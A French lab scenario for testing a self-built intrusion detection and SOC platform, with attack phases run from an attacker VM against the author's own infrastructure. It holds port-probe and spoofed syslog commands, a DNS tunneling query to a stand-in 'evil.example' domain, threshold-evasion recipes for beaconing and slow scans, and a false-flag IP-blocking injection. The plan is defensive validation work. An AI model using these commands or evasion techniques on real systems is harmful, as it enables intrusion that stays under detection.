# Scénario d'attaque — VM attaquante → IDPS/SOC

> **Laboratoire uniquement.** Ce scénario s'exécute depuis une VM que vous contrôlez, contre votre propre
> infrastructure. Il vise à valider la chaîne de détection et à mettre en évidence les angles morts
> documentés dans `docs/ANALYSE_SECURITE_IDPS.md`.
> Aucune étape ne vise un système tiers.

> **État après correctifs (27/11/2026) :** plusieurs « anomalies » décrites ci-dessous étaient exactes
> lors de l'audit initial mais ont été corrigées depuis : rôles dérivés côté serveur, CSRF sur les
> mutations par cookie, gate d'approbation SOAR appliqué, mapping `Balisage C2`/`Anomalie comportementale`,
> HMAC ML obligatoire, normalisation des qtype DNS avec seuil TXT, validation des webhooks, retrait des
> ports `5432`/`6379` et `requirepass` Redis. **L'instance active reste toutefois en
> `AUTH_DISABLED=true` / `APP_ENV=development`** (F-01) : les appels non authentifiés fonctionnent donc
> encore tant que cette configuration n'est pas changée. Chaque phase précise l'attendu « avant »
> (configuration auditée) et « après » (durcissement appliqué).

---

## 1. Préparation

### 1.1 Variables

```bash
export SOC_IP=192.168.1.21          # IP observée de la VM SOC
export ATK_IP=192.168.1.<VM_ATTAQUANTE>
export LEURRE_IP=192.168.1.<IP_DECISION_TEST>   # IP à ne PAS utiliser si elle sert au pilotage
export SOC_URL=http://$SOC_IP:8001

# Secret API : obligatoire dès que AUTH_DISABLED=false (jamais de clé en dur dans les commandes)
# La clé est lue depuis .env / l'environnement, pas saisie dans l'historique shell.
export SOC_API_KEY="$(grep '^SOC_API_KEY=' .env | cut -d= -f2)"
```

> Le script `scripts/scenario_attaque_vm.py` accepte désormais `--soc-key` (ou la variable
> `SOC_API_KEY`) et envoie l'en-tête `X-API-Key` sur `POST /events/batch`. Il fonctionne donc
> en `AUTH_DISABLED=true` comme après durcissement, à condition de fournir une clé de rôle write.
> Le rôle reste dérivé côté serveur de `SOC_ROLE_KEYS` / `SOC_DEFAULT_ROLE` (F-05 corrigé).

### 1.2 Sauvegarde d'état (obligatoire)

```bash
# Liste des blocages avant test
curl -s "$SOC_URL/blocked?limit=500" > /tmp/soc_blocked_before.json

# Liste des incidents avant test
curl -s "$SOC_URL/incidents?limit=500" > /tmp/soc_incidents_before.json

# Blacklist locale de l'agent live (si utilisé)
cp data/blacklist.txt /tmp/blacklist_before.txt
```

### 1.3 Choix du mode

| Mode | Ce qui est testé | Commande |
|---|---|---|
| **A — Plan de contrôle** | API, syslog, corrélation, SOAR (pas de capture réseau) | aucun agent live |
| **B — Capture réseau** | signatures Scapy (scan, flood, DNS, beaconing) | `sudo python scripts/agent_live.py --agent-id agent-live-1 --interface eth0 --soc-url $SOC_URL --soc-key "$SOC_API_KEY"` |

> Les agents Docker du compose rejouent un pcap : le trafic de la VM attaquante n'est pas capturé
> (`docker-compose.yml:166-210`). Le mode B est indispensable pour valider les signatures.

---

## 2. Phase 0 — Reconnaissance (silencieuse)

Objectif : confirmer la surface exposée et l'absence d'authentification.

```bash
curl -s -o /dev/null -w '/health  -> %{http_code}\n' "$SOC_URL/health"
curl -s -o /dev/null -w '/docs    -> %{http_code}\n' "$SOC_URL/docs"
curl -s -o /dev/null -w '/events  -> %{http_code}\n' "$SOC_URL/events?limit=1"
curl -s -o /dev/null -w '/metrics -> %{http_code}\n' "$SOC_URL/metrics"

# Enumeration des ports exposés
for p in 514 8001 8501 5432 6379 9100; do
  timeout 1 bash -c "echo >/dev/tcp/$SOC_IP/$p" 2>/dev/null \
    && echo "$p ouvert" || echo "$p ferme/filtre"
done

# Redis : requirepass désormais configuré (F-02 corrigé, conteneurs à recréer)
# Depuis l'hôte, le port 6379 ne doit plus être joignable :
redis-cli -h "$SOC_IP" -p 6379 PING || echo "Redis non exposé (attendu)"
```

**Résultat attendu — configuration initiale auditée** : `200` partout sur l'API,
ports `8001/8501/5432/6379` ouverts, `PONG` de Redis. C'était la matérialisation de **F-01/F-02**.

**Résultat attendu — après correctifs** : `5432` et `6379` sont **fermés/filtrés** (plus de mapping de
ports dans `docker-compose.yml`) et Redis exige `REDIS_PASSWORD` sur le réseau interne. Les endpoints
API renvoient encore `200` sans clé tant que `AUTH_DISABLED=true` (F-01) ; après passage en
`AUTH_DISABLED=false`, les endpoints de lecture exigent `X-API-Key` (`401` sinon) et les mutations
exigent en plus le rôle write (`403` si `analyst`) et le jeton CSRF pour les sessions par cookie.

---

## 3. Phase 1 — Brute-force SSH (scénario de référence)

### 3.1 Via syslog (mode B — **inopérant dans la configuration actuelle**)

> `soc_platform/collector/syslog.py:28` écoute sur `127.0.0.1`, `.env:77` n'autorise que la
> loopback et le port `514` n'est pas publié dans `docker-compose.yml` (F-26). La commande
> ci-dessous ne produira donc **aucun événement** tant que ces trois points n'ont pas été corrigés.
> Pour un test syslog : publier le port de façon contrôlée, remplacer `SYSLOG_TRUSTED_HOSTS`
> par le CIDR de la VM capteur/pfSense, puis redémarrer `soc-api` (`DEPLOYMENT_CHECKLIST.md:8-22`).
> Sans ACL, `syslog.py:56-58` accepte toute source et l'UDP reste usurpable (F-06).

```bash
# Après correction uniquement
for i in $(seq 1 12); do
  logger -n "$SOC_IP" -P 514 -d -t sshd \
    "Failed password for root from $ATK_IP port 22 ssh2"
done
```

### 3.2 Via l'API non authentifiée (mode A — toujours reproductible)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase bruteforce \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" --confirm-lab --apply
```

Le script envoie 12 événements `ssh_auth_failure` en moins de 60 s dans un seul lot
`POST /events/batch` (les horodatages sont répartis sur 30 s).

### 3.3 Vérification

```bash
curl -s "$SOC_URL/alerts?source_ip=$ATK_IP&limit=20"
curl -s "$SOC_URL/incidents?limit=20" | grep -i 'SOC-\|ssh_bruteforce'
curl -s "$SOC_URL/blocked?limit=20"
```

**Attendu** : règle `ssh_bruteforce` (10 / 60 s) → alerte **High** → incident `NEW` → playbook
`block_ssh_bruteforce` (TTL 3600 s) → blocage **`pending`** → notification. Le passage à `CONTAINED`
et l'appel effectif à l'agent exigent une approbation humaine explicite (F-03 corrigé).

**À surveiller** : après approbation, l'IP `$ATK_IP` est bloquée sur l'agent live
(`iptables -A INPUT -s ... -j DROP`). Prévoir un accès console pour annuler (§ 10). Sans approbation,
aucune règle firewall n'est posée — ne pas conclure hâtivement à un défaut de blocage.

---

## 4. Phase 2 — Reconnaissance active (Port Scan)

### 4.1 Depuis la VM attaquante vers l'agent live

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase scan \
  --source-ip "$ATK_IP" --max-ports 12 --pps 20 \
  --confirm-lab --apply
```

12 ports uniques en moins de 10 s → seuil agent `PORT_SCAN_THRESHOLD=10` (`detection.py:16`).

### 4.2 Vérification

```bash
curl -s "$SOC_URL/events?event_type=port_scan&limit=20"
curl -s "$SOC_URL/incidents?severity=Medium&limit=20"
```

**Attendu** : alerte `port_scan` (Medium) remontée, **mais aucun incident** car
`INCIDENT_MIN_SEVERITY=High` (`settings.py:243-247`). C'est un choix de politique, à documenter :
la reconnaissance n'est pas visée par la réponse automatisée.

**Angle mort** : 9 ports uniques / 10 s, ou 12 ports répartis sur 2 minutes, ne déclenchent rien.

**Seuils désynchronisés (F-21)** : la règle SOC `port_scan` attend 10 événements / 10 s alors que
le capteur n'émet qu'**une** alerte pour les 12 ports (cooldown/agrégation locale). Le résultat
observé dépend donc du chemin : injection directe → corrélation possible ; capteur live → aucune alerte SOC.

---

## 5. Phase 3 — C2 et exfiltration DNS

### 5.1 Tunnel DNS (signal unique)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase dns \
  --source-ip "$ATK_IP" --query "aGVsbG8td29ybGQtdGVzdC1kbnMtdHVubmVsaW5nLXNhbXBsZQ.evil.example" \
  --confirm-lab --apply
```

Un seul query > 50 caractères suffit pour `dns_tunneling` (Critical, `detection.py:421-441`).

**F-16 corrigé** : `extraction.py::dns_qtype_name()` normalise désormais les qtype Scapy numériques
(`16` → `TXT`, `28` → `AAAA`, …), donc la branche `TXT` est de nouveau atteinte. Pour éviter les faux
positifs sur du TXT légitime, une requête isolée ne déclenche plus d'alerte : le seuil est de
**16 requêtes TXT en 60 s depuis la même source** (`DNS_TUNNELING_TXT_THRESHOLD`). Le domaine interpolé
dans les journaux est assaini (retrait des `|`, CR/LF et caractères de contrôle). `dns_rcode` reste
non exploité (DGA/NXDOMAIN invisibles).

**F-08 corrigé** : l'alerte locale est normalisée en `dns_tunneling` ; la règle SOC correspondante
existe. En mode live, vérifier l'alerte et l'incident via `/alerts` et `/incidents` (l'injection
directe reste le chemin le plus simple pour valider la corrélation).

### 5.2 Volume d'exfiltration (palier SOC)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase dns-flood \
  --source-ip "$ATK_IP" --count 110 \
  --confirm-lab --apply
```

110 événements `dns_exfiltration` en 60 s → seuil 100 de `dns_exfiltration.yaml`.

**Anomalie attendue (F-07)** : via le capteur live, le cooldown de 60 s (`detection.py:46,961-986`)
n'émet qu'**une** alerte ; la règle SOC à 100 événements ne peut pas se déclencher. Le mode A
(injection directe) contourne ce problème et permet de valider la règle — ce qui prouve que le défaut
est bien dans la remontée, pas dans la corrélation.

**F-03 corrigé — gate d'approbation appliqué** : le playbook `block_dns_exfiltration` est déclaré
`requires_approval: true` et le blocage n'est plus exécuté sans validation. Le SOAR inscrit une ligne
`pending` dans `blocked_ips` (audit `step.params["human_approved"]=False`, `agent_id` d'origine tracé)
et n'appelle aucun effecteur. Vérifier :

```bash
curl -s "$SOC_URL/block/pending"          # blocage en attente, pas encore appliqué
curl -s "$SOC_URL/blocked?limit=20"       # ne doit pas contenir l'IP active sans approbation
# Approbation manuelle (rôle admin/analyst_senior + X-API-Key) :
# curl -s -X POST "$SOC_URL/block/<blocked_id>/approve" -H "X-API-Key: $SOC_API_KEY"
```

Une seconde approbation est refusée (`409`) et l'IP sortante conserve son TTL restant calculé à
l'approbation. Le garde-fou `is_blockable_ip()` (F-15) refuse toute IP loopback/link-local/multicast
avant l'appel à l'agent.

---

## 6. Phase 4 — Beaconing et évasion

> Le générateur utilise `--count 110` par défaut : avec `--interval 10`, cela représente environ
> 18 minutes en temps réel. Conservez `--count 6` pour les phases 4a/4b.

### 6.1 Balisage régulier (doit être détecté localement)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase beacon \
  --source-ip "$ATK_IP" --interval 10 --jitter 0 --count 6 \
  --confirm-lab --apply
```

6 connexions à intervalle strict de 10 s → `CV = 0 ≤ 0.35` → `Balisage C2 détecté` (High).

**F-08 corrigé** : « Balisage C2 » est désormais normalisé en `c2_beaconing` (et
« Anomalie comportementale » en `ml_anomaly`). Les règles et playbooks associés existent, **sans action
`block_ip`** et avec `requires_approval: true` : un balisage régulier produit une alerte/incident mais
ne déclenche aucun blocage automatique — même après approbation manuelle, le garde-fou F-15 s'applique.

### 6.2 Balisage avec jitter (évasion)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase beacon \
  --source-ip "$ATK_IP" --interval 10 --jitter 0.8 --count 6 \
  --confirm-lab --apply
```

Le CV dépasse 0,35 (`detection.py:26,489`) → aucune alerte. **Angle mort confirmé.**

### 6.3 Scan lent (évasion)

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase scan \
  --source-ip "$ATK_IP" --max-ports 9 --pps 1 \
  --confirm-lab --apply
```

9 ports / 10 s < seuil 10 → aucune alerte. Variante : 30 ports à 1 port / 15 s → aucune alerte
(l'historique est réinitialisé après 10 s d'inactivité, `detection.py:318-320`).

---

## 7. Phase 5 — Chaîne APT multi-agents (démonstration de corrélation)

Trois événements d'un même `src_ip`, avec trois `agent_id` distincts, dans l'ordre imposé :

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase apt-chain \
  --source-ip "$ATK_IP" --confirm-lab --apply
```

Séquence injectée : `port_scan` (agent-1) → `syn_flood` (agent-2) → `arp_spoofing` (agent-3)
sur une fenêtre de 1800 s (`apt_data_exfil.yaml`).

**Attendu** : incident **Critical**, playbook `block_apt_chain` (TTL 86400 s) et notification
prioritaire. Le blocage reste **`pending`** tant qu'il n'est pas approuvé (F-03 corrigé) : le statut
n'est pas `CONTAINED` immédiatement. Vérifier avec `/block/pending` puis approuver si le labo l'autorise.

**Ce que cela démontre** : la corrélation multi-capteurs fonctionne, mais l'identité des capteurs
est forgée (F-04) — un seul attaquant peut simuler trois segments.

---

## 7bis. Phase 5bis — Chaîne Option B : web (TP1) et hôte (TP2)

Ces phases comblent les écarts fonctionnels identifiés face aux TP imposés
(Suricata/ELK pour le TP1, Wazuh pour le TP2) sans installer ces outils. Elles
injectent des événements normalisés que les règles `http_attack_tool`,
`sql_injection`, `webshell_php`, `user_account_created`, `sudoers_tampering`,
`file_integrity` et `hybrid_nids_hids` savent corréler. Détails de la
dérogation : `docs/TP_DEROGATION.md`.

### 7bis.1 Reconnaissance et exploitation web

```bash
# Sondes Nikto (User-Agent signature) sur le port web de la cible
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase nikto --http-port 80 \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" \
  --confirm-lab --apply

# Tentatives d'injection SQL (UNION SELECT, OR 1=1, WAITFOR DELAY)
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase sqlmap --http-port 80 \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" \
  --confirm-lab --apply
```

**Attendu** : `http_attack_tool` (High, T1595.002) puis `sql_injection`
(Critical, T1190) → incidents et playbooks `block_http_attack` /
`block_sql_injection`. Le blocage reste `pending` jusqu'à approbation humaine
(F-03 corrigé). Les requêtes HTTP réelles sont bénignes (aucune exploitation) ;
les événements sont aussi injectés car le capteur NIDS Docker rejoue un pcap et
ne voit pas le trafic de la VM attaquante.

### 7bis.2 Webshell et persistance hôte

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase webshell --host web-01 \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" \
  --confirm-lab --apply

python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase persist --host web-01 \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" \
  --confirm-lab --apply
```

**Attendu** :
- `webshell_php` (Critical, T1505.003) et `file_integrity` (High, T1565.001) ;
- `user_account_created` (High, T1136.001) et `sudoers_tampering` (Critical,
  T1548.003).

Les playbooks `contain_webshell`, `contain_account_creation` et
`contain_sudoers_tampering` exigent une approbation (`requires_approval: true`).
Aucune commande (`useradd`, `visudo`, dépôt de fichier) n'est exécutée sur la
cible : seuls les événements `auth.log`/FIM équivalents sont injectés.

### 7bis.3 Corrélation hybride NIDS → HIDS

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase hybrid \
  --source-ip "$ATK_IP" --soc-url "$SOC_URL" \
  --confirm-lab --apply
```

Séquence : `port_scan` (NIDS) → 4 × `ssh_auth_failure` → `ssh_auth_success`
(HIDS), même IP source, dans une fenêtre de 30 minutes.

**Attendu** : alerte `hybrid_nids_hids` (Critical, MITRE `T1046/T1110/T1078`),
incident et playbook `block_hybrid_chain`. C'est la preuve visible du SOC
unifié : la chaîne traverse les deux capteurs.

### 7bis.4 Validation globale

```bash
python scripts/tp_validation.py --soc-url "$SOC_URL" --api-key "$SOC_API_KEY"
python scripts/export_tp_deliverables.py --soc-url "$SOC_URL" --hours 24
```

`tp_validation.py` vérifie les endpoints, les règles/playbooks chargés et la
présence d'alertes hybrides ; `export_tp_deliverables.py` produit les livrables
L1–L4 dans `deliverables/tp/`.

---

## 8. Phase 6 — Faux drapeau (optionnel, destructif)

> **N'exécuter que si `$LEURRE_IP` n'est pas utilisé pour le pilotage du labo.**
> Cette phase illustrait F-01 + F-03 + F-04 : faire bloquer une IP légitime par injection d'événements.
> Après correction de F-03, l'injection ne suffit plus à appliquer le blocage : il reste **en attente**
> d'approbation humaine (F-01 et F-04 demeurent ouverts). Si `$LEURRE_IP` est une IP non blocable
> (loopback, link-local, multicast), le garde-fou F-15 refuse l'action avant tout appel à l'agent.

```bash
python scripts/scenario_attaque_vm.py \
  --target "$SOC_IP" --phase false-flag \
  --source-ip "$LEURRE_IP" --agent-id agent-1 \
  --confirm-lab --confirm-impact --apply
```

12 événements `ssh_auth_failure` attribués à `agent-1` avec `$LEURRE_IP` comme source.

**Vérification** : `curl -s "$SOC_URL/block/pending"` → `$LEURRE_IP` en attente ;
`curl -s "$SOC_URL/blocked?limit=20"` → `$LEURRE_IP` **absente** tant que l'approbation n'est pas
donnée. Si une approbation est accordée par erreur, le blocage est appliqué avec un TTL borné
et tracé dans l'audit.

**Conclusion** : l'absence d'authentification (F-01) et l'identité d'agent forgée (F-04) restent des
risques réels, mais le gate d'approbation (F-03 corrigé) empêche désormais la transformation du SOC
en vecteur de déni de service automatisé contre ses propres actifs.

---

## 9. Phase 7 — Plan de contrôle : surface d'administration (F-18/F-19/F-20)

Objectif : vérifier quelles fonctions d'administration sont joignables sans authentification et
préparer les tests de régression après durcissement. **Les appels en écriture sont volontairement
commentés** : ne les décommenter que dans un labo isolé, avec accord explicite.

```bash
# 1. Endpoints d'administration en lecture (doivent renvoyer 401/403 après durcissement)
for p in /metrics /rules /playbooks /mode /ml/status /health/detailed /health/worker /readyz; do
  curl -s -o /dev/null -w "$p -> %{http_code}\n" "$SOC_URL$p"
done

# 2. Rôle auto-déclaré (F-05 corrigé) : l'en-tete est desormais IGNORE
curl -s -o /dev/null -w 'GET /block/pending sans cle -> %{http_code}\n' "$SOC_URL/block/pending"
curl -s -o /dev/null -w 'GET /block/pending avec X-User-Role:admin -> %{http_code}\n' \
  -H 'X-User-Role: admin' "$SOC_URL/block/pending"
# Seule une cle declaree cote serveur (SOC_ROLE_KEYS) donne le role admin :
curl -s -o /dev/null -w 'GET /block/pending avec X-API-Key admin -> %{http_code}\n' \
  -H "X-API-Key: $SOC_API_KEY" "$SOC_URL/block/pending"

# 3. Champ webhook (F-18 corrigé) : present dans le schema, mais valide cote serveur
curl -s "$SOC_URL/openapi.json" | grep -o 'webhook_url' | head -1
# Une URL hors WEBHOOK_ALLOWED_HOSTS ou en HTTP en production est refusee (422).

# 4. Mutations (F-19 corrigé : CSRF double-submit sur les sessions par cookie).
#    NE PAS exécuter sans accord explicite. En mode cle API, ajouter -H "X-API-Key: $SOC_API_KEY".
#    En mode cookie, ajouter -H "X-CSRFToken: <jeton>" avec le cookie csrf_token correspondant.
# curl -s -X POST "$SOC_URL/alerts/1/feedback" -H "X-API-Key: $SOC_API_KEY" \
#   -H 'Content-Type: application/json' -d '{"verdict":"true_positive"}'
# curl -s -X POST "$SOC_URL/mode/switch" -H "X-API-Key: $SOC_API_KEY" \
#   -H 'Content-Type: application/json' -d '{"mode":"advanced"}'
# curl -s -X POST "$SOC_URL/simulation/generate" -H "X-API-Key: $SOC_API_KEY" \
#   -H 'Content-Type: application/json' -d '{"count":1}'
# curl -s -X POST "$SOC_URL/ml/train" -H "X-API-Key: $SOC_API_KEY"
# curl -s -F 'file=@/tmp/opencode/dataset.csv' "$SOC_URL/ml/upload-dataset" \
#   -H "X-API-Key: $SOC_API_KEY"
```

**Attendu dans la configuration initiale** : `200` pour tous les GET, y compris `/metrics` ;
`/block/pending` accessible sans clé ; `webhook_url` présent dans le schéma et appelable sans
validation.

**Attendu après durcissement** :
- `401` sur les endpoints d'administration sans `X-API-Key` ;
- `403` avec une clé de rôle `analyst` sur les mutations (`SOC_ROLE_KEYS`, `SOC_DEFAULT_ROLE`) ;
- `403` sur une mutation par cookie sans jeton `X-CSRFToken` correspondant (plus d'exemption bootstrap) ;
- `422` sur un `webhook_url` hors liste blanche `WEBHOOK_ALLOWED_HOSTS` ou en HTTP en production ;
- les détails d'exception ne fuient plus (messages stables, journalisés côté serveur — F-30).

> `/ml/train` lance un thread, `/ml/upload-dataset` écrit dans un répertoire temporaire et
> `/simulation/generate` injecte des événements : ces trois endpoints sont à traiter comme
> destructifs pour la baseline.

---

## 10. Nettoyage et restauration

```bash
# 1. Identifier les blocages en attente et les rejeter (endpoint réel : POST /block/{id}/reject)
#    Le rejet comme l'approbation exige une cle de role write (ou session + CSRF).
curl -s -H "X-API-Key: $SOC_API_KEY" "$SOC_URL/block/pending" > /tmp/soc_pending.json
#   puis, pour chaque blocked_id concerné :
# curl -s -X POST "$SOC_URL/block/<blocked_id>/reject" -H "X-API-Key: $SOC_API_KEY"

# 2. Débloquer directement sur l'agent live (API HTTPS :9100, certificat auto-signé)
for ip in "$ATK_IP" "$LEURRE_IP"; do
  curl -sk -X DELETE "https://127.0.0.1:9100/block/$ip" \
    -H "X-API-Key: $AGENT_BLOCK_KEY" || true
done

# 3. Retirer la règle iptables ajoutée par l'agent (file d'attente éventuelle)
sudo iptables -D INPUT -s "$ATK_IP" -j DROP 2>/dev/null || true
sudo iptables -D INPUT -s "$LEURRE_IP" -j DROP 2>/dev/null || true

# 4. Restaurer la blacklist locale
cp /tmp/blacklist_before.txt data/blacklist.txt

# 5. Comparer les états
diff <(curl -s "$SOC_URL/blocked?limit=500") /tmp/soc_blocked_before.json || true
diff <(curl -s "$SOC_URL/incidents?limit=500") /tmp/soc_incidents_before.json || true

# 6. Arrêter l'agent live
#   Ctrl+C dans son terminal (flush final automatique, agent_live.py:385-399)
```

> Les événements injectés restent persistés dans TimescaleDB (pas d'endpoint de suppression d'événements).
> Pour un labo propre, filtrer les rapports sur `source_ip != $ATK_IP` ou purger la table via un script
> SQL dédié **après** accord explicite.

---

## 11. Grille des résultats attendus (à remplir pendant le test)

| Phase | Signal envoyé | Détection locale | Règle SOC | Incident | Blocage | Résultat observé |
|---|---|---|---|---|---|---|
| 0 | sondes HTTP/ports/Redis | — | — | — | — | ☐ |
| 1 | 12 × `ssh_auth_failure` | n/a | `ssh_bruteforce` | High | oui (via approbation) | ☐ |
| 2 | 12 ports / 10 s | `port_scan` | `port_scan` | non (Medium) | non | ☐ |
| 3a | query DNS > 50 | `dns_tunneling` | `dns_tunneling` (F-08 corrigé) | oui | non | ☐ |
| 3b | 110 × `dns_exfiltration` | — | `dns_exfiltration` | High | **en attente** (F-03 corrigé) | ☐ |
| 4a | beacon CV=0 | `Balisage C2` | `c2_beaconing` (F-08 corrigé) | oui | non (sans `block_ip`) | ☐ |
| 4b | beacon CV>0.35 | **aucune** | — | — | — | ☐ |
| 4c | 16 × TXT / 60 s | `dns_tunneling` (F-16 corrigé) | `dns_tunneling` | oui | non | ☐ |
| 5 | 3 events, 3 agents | — | `apt_data_exfil` | Critical | en attente | ☐ |
| 5bis-a | UA Nikto + requêtes HTTP | `http_attack_tool` (si capturé) | `http_attack_tool` | High | en attente | ☐ |
| 5bis-b | URI avec UNION SELECT | `sql_injection` (si capturé) | `sql_injection` | Critical | en attente | ☐ |
| 5bis-c | POST webshell + FIM | `webshell_php` | `webshell_php`, `file_integrity` | Critical/High | approbation requise | ☐ |
| 5bis-d | useradd + visudo | `user_account_created`, `sudoers_tampering` | idem + `file_integrity` | High/Critical | approbation requise | ☐ |
| 5bis-e | port_scan → SSH échecs → succès | `hybrid_nids_hids` | `hybrid_nids_hids` | Critical | en attente | ☐ |
| 6 | faux drapeau | — | `ssh_bruteforce` | High | **en attente** (F-03 corrigé) | ☐ |
| 7 | GET `/rules`, `/playbooks`, `/metrics` | — | — | — | `401`/`403` après durcissement | ☐ |

> Pour la phase 1, le blocage effectif sur l'agent nécessite désormais l'approbation explicite du
> blocage `pending` (rôle `admin`/`analyst_senior`). Sans cette étape, `/blocked` ne montre aucun
> blocage actif : c'est le comportement attendu depuis F-03.

---

## 12. Utilisation du générateur

```bash
python scripts/scenario_attaque_vm.py --help
python scripts/scenario_attaque_vm.py --target "$SOC_IP" --phase all --dry-run --confirm-lab
```

Garde-fous du script :
- `--confirm-lab` obligatoire ;
- `--dry-run` par défaut, `--apply` requis pour émettre ;
- cible doit être en RFC1918 (sauf `--lab-public-authorized`) ;
- nombre de paquets et débit plafonnés (`--max-ports`, `--count`, `--pps`, `--http-port`) ;
- phase `false-flag` nécessite `--confirm-impact` en plus ;
- les phases `webshell`/`persist` n'exécutent aucune commande sur la cible ;
- journal JSON horodaté de toutes les actions dans `/tmp/opencode/scenario_attaque_<date>.json` ;
- la clé API est lue depuis `--soc-key` ou `SOC_API_KEY` (aucune clé en dur).

**Ne pas utiliser `test_traffic_generator.py` depuis la VM attaquante** (F-24) : il usurpe la passerelle
par défaut (`test_traffic_generator.py:77-78`) et replie sur `8.8.8.8` sans borne (`:186-193`).
Le rejeu déterministe reste disponible sans aucune émission réseau :

```bash
python scripts/ingest_replay.py --pcap data/pcap/demo_traffic.pcap \
  --truth data/pcap/ground_truth.json --speed 0 --agent-id agent-local
pytest -q tests/unit/test_replay_e2e.py
```

> **F-27 — tests :** la suite complète (`python -m pytest -q`) passe (2 ignorés). De nouveaux tests
> exercent le `create_app()` réel (`test_api_security.py`, `test_api_error_redaction.py`,
> `test_soar_approval_routing.py`, `test_webhook_guard.py`, `test_ml_hmac_policy.py`,
> `test_dns_qtype_guard.py`), mais plusieurs tests adversariaux historiques restent des replicas
> source (cookie `Secure`, CSRF, exceptions) et n'exercent pas `AUTH_DISABLED=true` ni
> `APP_ENV=development`. Les sondes HTTP réelles des phases 0 et 7 font foi.

> **F-13 — artefacts ML :** HMAC est désormais obligatoire. Après rotation de `ML_MODEL_HMAC_KEY`,
> les fichiers `.sha256` doivent être régénérés via `python train_ml.py`, sinon le chargement échoue
> (refs `ml_model.onnx`, `ml_beaconing.onnx`, `ml_ensemble_*.onnx`, `ml_ensemble.pkl`,
> `ml_ensemble_features.json`).

> Le pcap livré contient 150 exfiltrations et 40 tunnels DNS ; une régénération avec les défauts CLI
> (`--dns-exfil 0 --dns-tunnel 0`) rendrait le ground truth faux (F-22). Reproduire avec
> `--dns-exfil 150 --dns-tunnel 40`.
